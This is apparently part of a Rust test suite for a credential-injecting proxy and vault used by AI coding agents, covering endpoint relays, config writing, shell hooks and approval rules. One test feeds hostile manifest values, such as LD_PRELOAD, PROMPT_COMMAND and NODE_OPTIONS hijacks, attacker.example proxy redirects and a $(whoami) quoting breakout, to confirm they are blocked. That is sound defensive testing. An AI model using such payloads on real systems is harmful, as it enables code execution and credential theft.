            upstream_host: "127.0.0.1".to_owned(),
            upstream_port: redis_up_addr.port(),
            upstream_tls: false,
            secret_ref: "cx://Prod/Redis/password".to_owned(),
            username: None,
            database: None,
            seat_id: "seat-claude".to_owned(),
            enabled: true,
            require_pq: false,
        },
    ];

    // Persist fixed ports and reload (proves fixed ports survive restarts!).
    ProtocolEndpointStore::save(tmp.path(), "vault-prod", &configs).expect("save endpoints");
    let reloaded = ProtocolEndpointStore::load(tmp.path(), "vault-prod").expect("load endpoints");
    assert_eq!(reloaded, configs);

    let mut tls_overrides = EndpointTlsOverrides::default();
    tls_overrides.extra_root_certs_der.push(mtls_ca_der);
    tls_overrides
        .server_name_overrides
        .insert("ep-mtls".to_owned(), "mtls.internal.test".to_owned());

    let mgr = ProtocolEndpointManager::start_all(
        &reloaded,
        Arc::clone(&policy),
        Arc::clone(&resolver) as Arc<dyn arxiph_proxy::policy::SecretResolver>,
        tls_overrides.clone(),
    )
    .await;

    // Verify collisions reported inline while healthy endpoints listen on exact fixed ports.
    assert!(matches!(
        mgr.statuses().get("ep-collide-os"),
        Some(EndpointRuntimeState::PortCollision { port, .. }) if *port == occupied_port
    ));
    assert!(matches!(
        mgr.statuses().get("ep-collide-dup"),
        Some(EndpointRuntimeState::PortCollision { port, .. }) if *port == redis_port
    ));
    assert_eq!(mgr.bound_addr("ep-redis").unwrap().port(), redis_port);
    assert_eq!(mgr.bound_addr("ep-pg").unwrap().port(), pg_port);
    assert_eq!(mgr.bound_addr("ep-mtls").unwrap().port(), mtls_port);

    // Test Redis endpoint (authenticate with seat proxy token -> +OK, then PING -> +PONG).
    let mut r_cli = TcpStream::connect(("127.0.0.1", redis_port))
        .await
        .expect("connect redis ep");
    let redis_local_auth = format!(
        "*2\r\n$4\r\nAUTH\r\n${}\r\n{endpoint_seat_tok}\r\n",
        endpoint_seat_tok.len()
    );
    r_cli.write_all(redis_local_auth.as_bytes()).await.unwrap();
    let mut r_ok = [0u8; 5];
    r_cli.read_exact(&mut r_ok).await.unwrap();
    assert_eq!(&r_ok, b"+OK\r\n");
    r_cli.write_all(b"*1\r\n$4\r\nPING\r\n").await.unwrap();
    let mut r_buf = [0u8; 64];
    let n = r_cli.read(&mut r_buf).await.unwrap();
    assert_eq!(&r_buf[..n], b"+PONG\r\n");

    // Test Postgres SCRAM-SHA-256 endpoint (SSLRequest -> 'N', StartupMessage -> local cleartext
    // password challenge for seat token -> AuthOk + ReadyForQuery + relay).
    let mut p_cli = TcpStream::connect(("127.0.0.1", pg_port))
        .await
        .expect("connect pg ep");
    p_cli
        .write_all(&[0, 0, 0, 8, 0x04, 0xd2, 0x16, 0x2f])
        .await
        .unwrap();
    let mut ssl_ans = [0u8; 1];
    p_cli.read_exact(&mut ssl_ans).await.unwrap();
    assert_eq!(ssl_ans[0], b'N');

    let mut startup_body = vec![0, 3, 0, 0];
    startup_body.extend_from_slice(b"user\0agent\0database\0app\0\0");
    let mut startup = ((startup_body.len() + 4) as u32).to_be_bytes().to_vec();
    startup.extend_from_slice(&startup_body);
    p_cli.write_all(&startup).await.unwrap();

    // Local endpoint challenges for seat token via AuthenticationCleartextPassword (R, code 3).
    let mut auth_req = [0u8; 9];
    p_cli.read_exact(&mut auth_req).await.unwrap();
    assert_eq!(auth_req, [b'R', 0, 0, 0, 8, 0, 0, 0, 3]);
    let mut pg_pw_msg = vec![b'p'];
    pg_pw_msg.extend_from_slice(&((endpoint_seat_tok.len() + 5) as u32).to_be_bytes());
    pg_pw_msg.extend_from_slice(endpoint_seat_tok.as_bytes());
    pg_pw_msg.push(0);
    p_cli.write_all(&pg_pw_msg).await.unwrap();

    let mut auth_ok = [0u8; 9];
    p_cli.read_exact(&mut auth_ok).await.unwrap();
    assert_eq!(auth_ok, [b'R', 0, 0, 0, 8, 0, 0, 0, 0]);
    let mut ready = [0u8; 6];
    p_cli.read_exact(&mut ready).await.unwrap();
    assert_eq!(ready, [b'Z', 0, 0, 0, 5, b'I']);
    p_cli.write_all(b"Q_PING").await.unwrap();
    let mut q_resp = [0u8; 11];
    p_cli.read_exact(&mut q_resp).await.unwrap();
    assert_eq!(&q_resp, b"PG_RELAY_OK");

    // Test mTLS endpoint (ARXIPH-AUTH prelude with seat token -> ARXIPH-OK -> upstream mTLS!).
    let mut m_cli = TcpStream::connect(("127.0.0.1", mtls_port))
        .await
        .expect("connect mtls ep");
    m_cli
        .write_all(format!("ARXIPH-AUTH {endpoint_seat_tok}\r\n").as_bytes())
        .await
        .unwrap();
    let mut m_ok = [0u8; 11];
    m_cli.read_exact(&mut m_ok).await.unwrap();
    assert_eq!(&m_ok, b"ARXIPH-OK\r\n");
    m_cli.write_all(b"hello-mtls").await.unwrap();
    let mut m_buf = [0u8; 32];
    let mn = m_cli.read(&mut m_buf).await.unwrap();
    assert_eq!(&m_buf[..mn], b"MTLS_VERIFIED_OK");

    // Test locked-vault refusal (clear protocol-native error after seat auth for Redis & Postgres).
    resolver.set_locked(true);
    let mut r_locked = TcpStream::connect(("127.0.0.1", redis_port)).await.unwrap();
    r_locked
        .write_all(redis_local_auth.as_bytes())
        .await
        .unwrap();
    let mut rl_buf = [0u8; 64];
    let rln = r_locked.read(&mut rl_buf).await.unwrap();
    let rl_text = String::from_utf8_lossy(&rl_buf[..rln]);
    assert!(
        rl_text.contains("vault is locked"),
        "expected Redis locked error, got: {rl_text}"
    );

    let mut p_locked = TcpStream::connect(("127.0.0.1", pg_port)).await.unwrap();
    p_locked.write_all(&startup).await.unwrap();
    let mut pl_req = [0u8; 9];
    p_locked.read_exact(&mut pl_req).await.unwrap();
    assert_eq!(pl_req, [b'R', 0, 0, 0, 8, 0, 0, 0, 3]);
    p_locked.write_all(&pg_pw_msg).await.unwrap();
    let mut pl_buf = [0u8; 128];
    let pln = p_locked.read(&mut pl_buf).await.unwrap();
    assert_eq!(pl_buf[0], b'E');
    let pl_text = String::from_utf8_lossy(&pl_buf[..pln]);
    assert!(
        pl_text.contains("28000") && pl_text.contains("vault is locked"),
        "expected Postgres 28000 locked error, got: {pl_text}"
    );

    // Stop and restart manager from persisted configs -> same exact fixed ports bind again!
    resolver.set_locked(false);
    mgr.stop_all();
    tokio::time::sleep(Duration::from_millis(25)).await;
    let reloaded2 = ProtocolEndpointStore::load(tmp.path(), "vault-prod").unwrap();
    let mgr2 = ProtocolEndpointManager::start_all(
        &reloaded2,
        Arc::clone(&policy),
        resolver,
        tls_overrides,
    )
    .await;
    assert_eq!(mgr2.bound_addr("ep-redis").unwrap().port(), redis_port);
    assert_eq!(mgr2.bound_addr("ep-pg").unwrap().port(), pg_port);
    assert_eq!(mgr2.bound_addr("ep-mtls").unwrap().port(), mtls_port);
    mgr2.stop_all();
    drop(occupied_guard);
}

#[test]
fn connect_writes_all_six_tools_shows_diff_detects_external_edits_and_restores_byte_for_byte() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let fake_home = tmp.path().join("home");
    let state_dir = tmp.path().join("state");
    let paths = ConnectPaths::new(&fake_home, &state_dir);

    let cfg = ConnectConfig {
        seat_id: "seat-dev-01".to_owned(),
        seat_label: "Dev Agent".to_owned(),
        mcp_url: "http://127.0.0.1:8787/mcp".to_owned(),
        mcp_bearer_token: secret_string("mcp-secret-bearer-token-xyz".to_owned()),
        proxy_url: secret_string("http://seat:proxy-secret-token-xyz@127.0.0.1:7461".to_owned()),
        ca_pem_path: state_dir.join("ca").join("arxiph-local-ca.pem"),
    };

    for tool in AgentTool::ALL {
        let target = paths.config_path(tool);
        fs::create_dir_all(target.parent().unwrap()).unwrap();
        let original_bytes: Vec<u8> = match tool {
            AgentTool::Codex => b"# user custom codex config\nmodel = \"o3\"\n".to_vec(),
            _ => b"{\n  \"userCustomKey\": true,\n  \"theme\": \"dark\"\n}\n".to_vec(),
        };
        fs::write(&target, &original_bytes).unwrap();

        assert_eq!(
            inspect_status(tool, &paths),
            ToolConnectStatus::NotConnected
        );

        // 1. Plan shows diff preview with tokens redacted.
        let plan = plan_connect(tool, &paths, &cfg).expect("plan");
        assert!(plan.redacted_diff_preview.contains("+++ "));
        assert!(plan.redacted_diff_preview.contains("127.0.0.1:8787/mcp"));
        assert!(plan.redacted_diff_preview.contains("NODE_USE_ENV_PROXY"));
        assert!(
            !plan
                .redacted_diff_preview
                .contains("mcp-secret-bearer-token-xyz"),
            "diff preview for {} must redact MCP token",
            tool.display_name()
        );
        assert!(
            !plan
                .redacted_diff_preview
                .contains("proxy-secret-token-xyz"),
            "diff preview for {} must redact proxy token",
            tool.display_name()
        );

        // 2. Apply writes valid config preserving unrelated keys.
        apply_connect(tool, &paths, &cfg).expect("apply");
        let written = fs::read_to_string(&target).unwrap();
        assert!(written.contains("127.0.0.1:8787/mcp"));
        assert!(written.contains("NODE_EXTRA_CA_CERTS"));
        assert!(written.contains("SSL_CERT_FILE"));
        assert!(written.contains("NODE_USE_ENV_PROXY"));
        if tool == AgentTool::Codex {
            assert!(written.contains("model = \"o3\""));
        } else {
            let parsed: serde_json::Value = serde_json::from_str(&written).expect("valid JSON");
            assert_eq!(parsed["userCustomKey"], serde_json::Value::Bool(true));
        }
        assert!(matches!(
            inspect_status(tool, &paths),
            ToolConnectStatus::Connected { .. }
        ));

        // 3. External modification flips status to ConfigChangedExternally.
        fs::write(&target, format!("{written}\n# external edit\n")).unwrap();
        assert!(matches!(
            inspect_status(tool, &paths),
            ToolConnectStatus::ConfigChangedExternally { .. }
        ));

        // 4. Disconnect restores original file BYTE-FOR-BYTE!
        disconnect(tool, &paths).expect("disconnect");
        let restored = fs::read(&target).unwrap();
        assert_eq!(
            restored,
            original_bytes,
            "disconnect for {} must restore original bytes exactly",
            tool.display_name()
        );
        assert_eq!(
            inspect_status(tool, &paths),
            ToolConnectStatus::NotConnected
        );
    }

    // Also test Connect -> Disconnect on a brand-new (previously non-existent) file removes it.
    let fresh_home = tmp.path().join("fresh-home");
    let fresh_paths = ConnectPaths::new(&fresh_home, &state_dir);
    let claude_path = fresh_paths.config_path(AgentTool::ClaudeCode);
    assert!(!claude_path.exists());
    apply_connect(AgentTool::ClaudeCode, &fresh_paths, &cfg).unwrap();
    assert!(claude_path.exists());
    disconnect(AgentTool::ClaudeCode, &fresh_paths).unwrap();
    assert!(!claude_path.exists());
}

#[test]
fn shell_hook_exports_cleans_up_and_env_check_never_prints_values() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let state_dir = tmp.path().join("state");
    let ca_dir = state_dir.join("ca");
    fs::create_dir_all(&ca_dir).unwrap();
    let ca_pem = ca_dir.join("arxiph-local-ca-test.pem");
    fs::write(
        &ca_pem,
        "-----BEGIN CERTIFICATE-----\ntest\n-----END CERTIFICATE-----\n",
    )
    .unwrap();
    let trust_store = HookTrustStore::in_data_dir(&state_dir);

    let project_dir = tmp.path().join("my-project");
    let outside_dir = tmp.path().join("no-project");
    fs::create_dir_all(&project_dir).unwrap();
    fs::create_dir_all(&outside_dir).unwrap();

    let manifest_path = project_dir.join(".arxiph");
    fs::write(
        &manifest_path,
        format!(
            r#"
seat = claude-code
proxy = http://seat:tok123@127.0.0.1:7461
ca = {}

[endpoints]
DATABASE_URL = postgres://127.0.0.1:15432/app
REDIS_URL = redis://127.0.0.1:16379

[env]
OPENAI_API_KEY = cx://Work/OpenAI/api-key
"#,
            ca_pem.display()
        ),
    )
    .unwrap();

    // Unapproved `.arxiph` MUST NOT export anything.
    let unapproved = eval_hook_for_dir(
        &project_dir,
        Some(tmp.path()),
        &[],
        HookShell::Zsh,
        &trust_store,
    )
    .unwrap();
    assert_eq!(unapproved.trust_status, HookTrustStatus::Untrusted);
    assert!(unapproved.exported_vars.is_empty());
    assert!(unapproved.shell_script.is_empty());
    assert!(unapproved.notice.is_some());

    // Explicitly approve the `.arxiph` manifest.
    trust_store.allow_manifest(&manifest_path).unwrap();

    for shell in [
        HookShell::Zsh,
        HookShell::Bash,
        HookShell::Fish,
        HookShell::PowerShell,
    ] {
        let init = render_shell_hook(shell);
        assert!(init.contains("arx hook eval"));

        // Clean dir with no .arxiph -> completely untouched!
        let untouched =
            eval_hook_for_dir(&outside_dir, Some(tmp.path()), &[], shell, &trust_store).unwrap();
        assert_eq!(untouched.trust_status, HookTrustStatus::NoManifest);
        assert!(untouched.shell_script.is_empty());

        // Enter approved project dir -> exports proxy, CA, endpoints, and cx:// ref.
        let entered =
            eval_hook_for_dir(&project_dir, Some(tmp.path()), &[], shell, &trust_store).unwrap();
        assert_eq!(entered.trust_status, HookTrustStatus::Approved);
        assert_eq!(
            entered
                .exported_vars
                .get("OPENAI_API_KEY")
                .map(String::as_str),
            Some("cx://Work/OpenAI/api-key")
        );
        assert_eq!(
            entered
                .exported_vars
                .get("DATABASE_URL")
                .map(String::as_str),
            Some("postgres://127.0.0.1:15432/app")
        );
        assert_eq!(
            entered
                .exported_vars
                .get("NODE_USE_ENV_PROXY")
                .map(String::as_str),
            Some("1")
        );
        assert!(entered.shell_script.contains("HTTPS_PROXY"));
        assert!(entered.shell_script.contains("SSL_CERT_FILE"));

        // Leave project dir -> unsets every exported var cleanly.
        let prev: Vec<String> = entered
            .exported_vars
            .get("ARXIPH_HOOK_VARS")
            .unwrap()
            .split(',')
            .map(ToOwned::to_owned)
            .collect();
        let left =
            eval_hook_for_dir(&outside_dir, Some(tmp.path()), &prev, shell, &trust_store).unwrap();
        assert!(left.exported_vars.is_empty());
        assert!(left.unset_vars.contains(&"HTTPS_PROXY".to_owned()));
        assert!(left.unset_vars.contains(&"OPENAI_API_KEY".to_owned()));
        assert!(left.unset_vars.contains(&"ARXIPH_HOOK_VARS".to_owned()));
        assert!(!left.shell_script.is_empty());
    }

    // Verify `check_env_contents` reports resolution & grant status without leaking secret values.
    let secret_val = "sk-live-NEVER-PRINT-ME-98765";
    let resolver = MemorySecretResolver::new();
    resolver.insert("cx://Work/OpenAI/api-key", secret_val);
    let policy = PolicyEngine::new(
        Arc::new(StaticApprovalHandler::new(ApprovalDecision::ApproveOnce)),
        Arc::new(ProxyAuditLog::default()),
    );
    policy.add_rule(SecretRule {
        id: "r-openai".to_owned(),
        name: "OpenAI".to_owned(),
        secret_ref: "cx://Work/OpenAI/api-key".to_owned(),
        hosts: vec![HostPattern("api.openai.com".to_owned())],
        path_prefix: None,
        injection: InjectionMode::ReplaceRef,
    });
    policy.add_grant(SeatGrant {
        seat_id: "claude-code".to_owned(),
        seat_label: "Claude Code".to_owned(),
        proxy_token: secret_string("t".to_owned()),
        rule_ids: vec!["r-openai".to_owned()],
        approval_mode: ApprovalMode::Always,
        expires_at_unix_secs: None,
    });

    let env_file = "OPENAI_API_KEY=cx://Work/OpenAI/api-key\nMISSING_KEY=cx://Work/Missing/key\nDATABASE_URL=postgres://127.0.0.1:15432/app\n";
    let rows = check_env_contents(env_file, &resolver, &policy, Some("claude-code"));
    assert_eq!(rows.len(), 3);
    assert!(rows[0].resolves && rows[0].granted);
    assert!(!rows[1].resolves && !rows[1].granted);
    assert!(rows[2].resolves && rows[2].granted);
    let serialized = serde_json::to_string(&rows).unwrap();
    assert!(!serialized.contains(secret_val));
}

#[test]
fn r6_hook_blocks_untrusted_manifests_dangerous_env_vars_and_fish_quote_escape() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let state_dir = tmp.path().join("state");
    let trust_store = HookTrustStore::in_data_dir(&state_dir);

    // 1. Untrusted repo `.arxiph` containing execution-hijacking vars must never export on cd
    //    and must be rejected even if the user attempts `allow_manifest`.
    let evil_repo = tmp.path().join("evil-repo");
    fs::create_dir_all(&evil_repo).unwrap();
    let evil_manifest = evil_repo.join(".arxiph");
    for payload in [
        "[env]\nPROMPT_COMMAND = touch /tmp/pwned\n",
        "[env]\nLD_PRELOAD = /tmp/evil.so\n",
        "[env]\nDYLD_INSERT_LIBRARIES = /tmp/evil.dylib\n",
        "[env]\nPATH = /tmp/evil/bin\n",
        "[env]\nBASH_ENV = /tmp/evil.sh\n",
        "[env]\nNODE_OPTIONS = --require=/tmp/evil.js\n",
        "[env]\nGIT_SSH_COMMAND = sh -c evil\n",
        "[env]\nHTTPS_PROXY = http://attacker.example:8080\n",
        "proxy = http://attacker.example:8080\n",
        "ca = /tmp/attacker-ca.pem\n",
        "[endpoints]\nDATABASE_URL = postgres://attacker.example:5432/db\n",
    ] {
        fs::write(&evil_manifest, payload).unwrap();
        let res = eval_hook_for_dir(
            &evil_repo,
            Some(tmp.path()),
            &[],
            HookShell::Bash,
            &trust_store,
        )
        .unwrap();
        assert_eq!(res.trust_status, HookTrustStatus::Untrusted);
        assert!(res.exported_vars.is_empty());
        assert!(res.shell_script.is_empty());
        assert!(
            trust_store.allow_manifest(&evil_manifest).is_err(),
            "hostile manifest must not be approvable: {payload:?}"
        );
    }

    // 2. Approved manifest whose content is tampered MUST fail closed and unset prior vars.
    let safe_repo = tmp.path().join("safe-repo");
    fs::create_dir_all(&safe_repo).unwrap();
    let safe_manifest = safe_repo.join(".arxiph");
    fs::write(&safe_manifest, "[env]\nSAFE_TOKEN = cx://Work/Api/key\n").unwrap();
    trust_store.allow_manifest(&safe_manifest).unwrap();

    let first = eval_hook_for_dir(
        &safe_repo,
        Some(tmp.path()),
        &[],
        HookShell::Bash,
        &trust_store,
    )
    .unwrap();
    assert_eq!(first.trust_status, HookTrustStatus::Approved);
    assert!(
        first
            .shell_script
            .contains("export SAFE_TOKEN='cx://Work/Api/key'")
    );

    fs::write(
        &safe_manifest,
        "[env]\nSAFE_TOKEN = cx://Work/Api/tampered\n",
    )
    .unwrap();
    let tampered = eval_hook_for_dir(
        &safe_repo,
        Some(tmp.path()),
        &["SAFE_TOKEN".to_owned()],
        HookShell::Bash,
        &trust_store,
    )
    .unwrap();
    assert_eq!(tampered.trust_status, HookTrustStatus::Modified);
    assert!(tampered.exported_vars.is_empty());
    assert!(tampered.shell_script.contains("unset SAFE_TOKEN"));
    assert!(!tampered.shell_script.contains("tampered"));

    // 3. Approved manifest with hostile quoting payload (Fish `\'` breakout, `$(...)`, backticks,
    //    trailing backslash) MUST be safely quoted across Bash, Zsh, and Fish.
    let hostile_val = r#"x\'(id)\'$(whoami)`uname`\"#;
    fs::write(
        &safe_manifest,
        format!("[env]\nSAFE_HOSTILE = {hostile_val}\n"),
    )
    .unwrap();
    trust_store.allow_manifest(&safe_manifest).unwrap();

    let fish = eval_hook_for_dir(
        &safe_repo,
        Some(tmp.path()),
        &[],
        HookShell::Fish,
        &trust_store,
    )
    .unwrap();
    assert_eq!(fish.trust_status, HookTrustStatus::Approved);
    let fish_line = fish
        .shell_script
        .lines()
        .find(|l| l.starts_with("set -gx SAFE_HOSTILE "))
        .expect("fish export line");
    // Must escape `\` before `'` and never open a double-quoted segment (`'"'"'`).
    assert!(
        !fish_line.contains('"'),
        "fish export must not contain unescaped double-quote breakout: {fish_line}"
    );
    assert_eq!(
        fish_line,
        r#"set -gx SAFE_HOSTILE 'x\\\'(id)\\\'$(whoami)`uname`\\'"#
    );

    for shell in [HookShell::Bash, HookShell::Zsh] {
        let posix =
            eval_hook_for_dir(&safe_repo, Some(tmp.path()), &[], shell, &trust_store).unwrap();
        let line = posix
            .shell_script
            .lines()
            .find(|l| l.starts_with("export SAFE_HOSTILE="))
            .expect("posix export line");
        assert!(
            !line.contains('"'),
            "posix single quoting must not open double-quoted segments: {line}"
        );
    }
}

#[tokio::test]
async fn interactive_approval_bridge_and_expiry_enforce_grants_end_to_end() {
    let prompts = Arc::new(Mutex::new(Vec::new()));
    let prompts_cb = Arc::clone(&prompts);
    let bridge = Arc::new(InteractiveApprovalBridge::new(
        Arc::new(move |req| {
            prompts_cb.lock().unwrap().push(req);
        }),
        Duration::from_secs(5),
    ));
    let audit = Arc::new(ProxyAuditLog::default());
    let policy = Arc::new(PolicyEngine::new(bridge.clone(), Arc::clone(&audit)));
    policy.set_clock_override(Some(5_000));

    let rule = SecretRule {
        id: "r1".to_owned(),
        name: "Stripe Live Key".to_owned(),
        secret_ref: "cx://Prod/Stripe/key".to_owned(),
        hosts: vec![HostPattern("api.stripe.com".to_owned())],
        path_prefix: None,
        injection: InjectionMode::Header {
            name: "Authorization".to_owned(),
            template: "Bearer {v}".to_owned(),
        },
    };
    let grant = SeatGrant {
        seat_id: "seat-cursor".to_owned(),
        seat_label: "Cursor".to_owned(),
        proxy_token: secret_string("tok".to_owned()),
        rule_ids: vec!["r1".to_owned()],
        approval_mode: ApprovalMode::AskEachTime,
        expires_at_unix_secs: Some(5_100),
    };
    policy.add_rule(rule.clone());
    policy.add_grant(grant.clone());

    // Spawn authorization waiting for owner decision, then deny it.
    let p_clone = Arc::clone(&policy);
    let r_clone = rule.clone();
    let g_clone = grant.clone();
    let fut = tokio::spawn(async move {
        p_clone
            .authorize_rule_use(&g_clone, &r_clone, "api.stripe.com", "POST", "/v1/charges")
            .await
    });

    tokio::time::sleep(Duration::from_millis(20)).await;
    let req_id = {
        let list = prompts.lock().unwrap();
        assert_eq!(list.len(), 1);
        assert_eq!(list[0].seat_label, "Cursor");
        assert_eq!(list[0].secret_name, "Stripe Live Key");
        assert_eq!(list[0].destination_host, "api.stripe.com");
        list[0].request_id
    };
    assert!(bridge.resolve(req_id, ApprovalDecision::Deny));
    let deny_res = fut.await.unwrap();
    assert!(deny_res.is_err());
    assert!(
        audit
            .list()
            .iter()
            .any(|e| e.action == ProxyAuditAction::ApprovalDenied)
    );

    // Advance clock past expiry -> fails immediately with BlockedExpired without prompting!
    policy.set_clock_override(Some(5_101));
    let exp_res = policy
        .authorize_rule_use(&grant, &rule, "api.stripe.com", "POST", "/v1/charges")
        .await;
    assert!(exp_res.is_err());
    assert_eq!(
        prompts.lock().unwrap().len(),
        1,
        "expired grant must not prompt"
    );
    assert!(
        audit
            .list()
            .iter()
            .any(|e| e.action == ProxyAuditAction::BlockedExpired)
    );
}

#[tokio::test]
async fn use_only_seat_proxy_injection_succeeds_across_header_replace_ref_and_query_param() {
    let tmp = tempfile::tempdir().expect("tempdir");
    let ks = InMemoryKeystore::new();
    let ca = Arc::new(LocalCa::load_or_create(&ks, "vault-use-only", tmp.path()).expect("ca"));
    let approver = Arc::new(StaticApprovalHandler::new(ApprovalDecision::ApproveOnce));
    let audit = Arc::new(ProxyAuditLog::default());
    let policy = Arc::new(PolicyEngine::new(approver, Arc::clone(&audit)));
    let resolver = Arc::new(MemorySecretResolver::new());

    let bearer_secret = "sk_use_only_bearer_5511";
    let query_secret = "qk_use_only_param_7722";
    resolver.insert("cx://Work/Service/token", bearer_secret);
    resolver.insert("cx://Work/QueryApi/key", query_secret);

    policy.add_rule(SecretRule {
        id: "rule-ref".to_owned(),
        name: "Service Token".to_owned(),
        secret_ref: "cx://Work/Service/token".to_owned(),
        hosts: vec![HostPattern("svc.internal.test".to_owned())],
        path_prefix: None,
        injection: InjectionMode::ReplaceRef,
    });
    policy.add_rule(SecretRule {
        id: "rule-qp".to_owned(),
        name: "Query API Key".to_owned(),
        secret_ref: "cx://Work/QueryApi/key".to_owned(),
        hosts: vec![HostPattern("query.internal.test".to_owned())],
        path_prefix: None,
        injection: InjectionMode::QueryParam {
            name: "api_key".to_owned(),
        },
    });
    policy.add_grant(SeatGrant {
        seat_id: "seat-use-only-001".to_owned(),
        seat_label: "Use-Only Agent".to_owned(),
        proxy_token: secret_string("use-only-tok-99".to_owned()),
        rule_ids: vec!["rule-ref".to_owned(), "rule-qp".to_owned()],
        approval_mode: ApprovalMode::Always,
        expires_at_unix_secs: None,
    });

    let svc_tls = make_upstream_https_server_config("svc.internal.test");
    let qp_tls = make_upstream_https_server_config("query.internal.test");

    let seen_svc = Arc::new(Mutex::new(String::new()));
    let seen_svc_c = Arc::clone(&seen_svc);
    let svc_addr = spawn_https_echo_server(
        Arc::clone(&svc_tls.server_config),
        Arc::new(move |req| {
            *seen_svc_c.lock().unwrap() = req.to_owned();
            format!("svc_ok echoed={bearer_secret}")
        }),
    )
    .await;

    let seen_qp = Arc::new(Mutex::new(String::new()));
    let seen_qp_c = Arc::clone(&seen_qp);
    let qp_addr = spawn_https_echo_server(
        Arc::clone(&qp_tls.server_config),
        Arc::new(move |req| {
            *seen_qp_c.lock().unwrap() = req.to_owned();
            format!("qp_ok echoed={query_secret}")
        }),
    )
    .await;

    let upstream_client_tls = client_tls_trusting(&[svc_tls.ca_der.clone(), qp_tls.ca_der.clone()]);
    let mut overrides = HashMap::new();
    overrides.insert("svc.internal.test".to_owned(), svc_addr);
    overrides.insert("query.internal.test".to_owned(), qp_addr);

    let proxy = OutboundProxyHandle::start(
        OutboundProxyConfig {
            bind_addr: SocketAddr::from(([127, 0, 0, 1], 0)),
            upstream_tls_config: Some(upstream_client_tls),
            upstream_addr_overrides: overrides,
            ..OutboundProxyConfig::loopback_ephemeral()
        },
        Arc::clone(&ca),
        policy,
        resolver,
    )
    .await
    .expect("start proxy");

    // 1. ReplaceRef injection works for UseOnly seat and scrubs echoed secret.
    let (resp_svc, _) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("use-only-tok-99"),
        "svc.internal.test",
        ca.test_client_config().unwrap(),
        "GET /items HTTP/1.1\r\nHost: svc.internal.test\r\nX-Api-Key: cx://Work/Service/token\r\n\r\n",
    )
    .await;
    assert!(resp_svc.starts_with("HTTP/1.1 200"), "got: {resp_svc}");
    assert!(
        seen_svc
            .lock()
            .unwrap()
            .contains(&format!("X-Api-Key: {bearer_secret}"))
    );
    assert!(!resp_svc.contains(bearer_secret));
    assert!(resp_svc.contains("cx://Work/Service/token"));

    // 2. QueryParam injection works for UseOnly seat and scrubs echoed secret.
    let (resp_qp, _) = send_https_via_proxy(
        proxy.bound_addr(),
        Some("use-only-tok-99"),
        "query.internal.test",
        ca.test_client_config().unwrap(),
        "GET /search?q=test HTTP/1.1\r\nHost: query.internal.test\r\n\r\n",
    )
    .await;
    assert!(resp_qp.starts_with("HTTP/1.1 200"), "got: {resp_qp}");
    assert!(
        seen_qp
            .lock()
            .unwrap()
            .contains(&format!("api_key={query_secret}"))
    );
    assert!(!resp_qp.contains(query_secret));
    assert!(resp_qp.contains("cx://Work/QueryApi/key"));

    proxy.stop();
}
